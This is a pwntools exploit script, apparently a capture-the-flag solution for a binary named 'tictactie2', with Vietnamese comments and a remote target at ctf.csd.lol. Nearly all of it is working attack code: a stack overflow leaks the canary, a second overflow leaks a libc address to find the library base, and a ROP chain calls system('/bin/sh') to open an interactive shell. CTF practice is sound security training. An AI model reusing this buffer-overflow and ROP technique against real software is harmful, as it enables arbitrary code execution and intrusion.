from pwn import *

# Cấu hình
exe = ELF('./tictactie2')
libc = ELF('./libc.so.6')
context.binary = exe
context.log_level = 'info'
# context.terminal = ['cmd.exe', '/c', 'start', 'cmd.exe', '/c', 'wsl.exe']

def start():
    return process(['./ld-linux-x86-64.so.2', './tictactie2'], env={"LD_PRELOAD": "./libc.so.6"})
    return remote('ctf.csd.lol', 8888)

p = start()

gdb.attach(p, gdbscript='''
b *0x00101dda
c
''')

def win_game():
    p.sendlineafter(b'(y/n): ', b'y')
    p.sendlineafter(b'(a1-c3): ', b'`0')

def solve():
    # --- VÒNG 1: LEAK CANARY ---
    log.info("--- Round 1: Leaking Canary ---")
    win_game()
    
    # Gửi 265 byte lấp đầy tới \x00 của Canary
    payload_1 = b'A' * 265
    p.sendafter(b'remembered by?\n', payload_1)
    
    p.recvuntil(b'A' * 265)
    canary_raw = p.recv(7)
    canary = u64(b'\x00' + canary_raw)
    
    log.success(f"Canary leaked: {hex(canary)}")
    
    p.sendlineafter(b'(y/n): ', b'y')

    # --- VÒNG 2: LEAK LIBC ---
    log.info("--- Round 2: Leaking Libc ---")
    win_game()
    
    # Return Address nằm CHÍNH XÁC ở offset 280
    payload_2 = b'A' * 280
    p.sendafter(b'remembered by?\n', payload_2)
    
    p.recvuntil(b'A' * 280)
    leak_raw = p.recv(6) + b'\x00\x00'
    leak_addr = u64(leak_raw)
    
    log.info(f"Leaked Libc Address: {hex(leak_addr)}")
    
    # Libc Base chuẩn 100%
    libc.address = leak_addr - 0x2a1ca
    log.success(f"Libc Base: {hex(libc.address)}")
    
    p.sendlineafter(b'(y/n): ', b'y')

    # --- VÒNG 3: GET SHELL ---
    log.info("--- Round 3: ROP Chain ---")
    win_game()
    
    rop = ROP(libc)
    pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
    ret     = rop.find_gadget(['ret'])[0]
    bin_sh  = next(libc.search(b'/bin/sh'))
    system  = libc.symbols['system']

    # Cấu trúc Stack:
    # - 264 byte rác
    # - 8 byte Canary
    # - 8 byte padding (tVar1 hoặc đệm)
    # - Offset 280: Return Address
    
    payload_3 = flat(
        b'A' * 264,
        p64(canary),
        b'B' * 8,
        p64(ret),
        p64(pop_rdi),
        p64(bin_sh),
        p64(system)
    )
    
    
    p.sendafter(b'remembered by?\n', payload_3)
    p.sendlineafter(b'(y/n): ', b'n') 
    
    p.interactive()

if __name__ == "__main__":
    solve()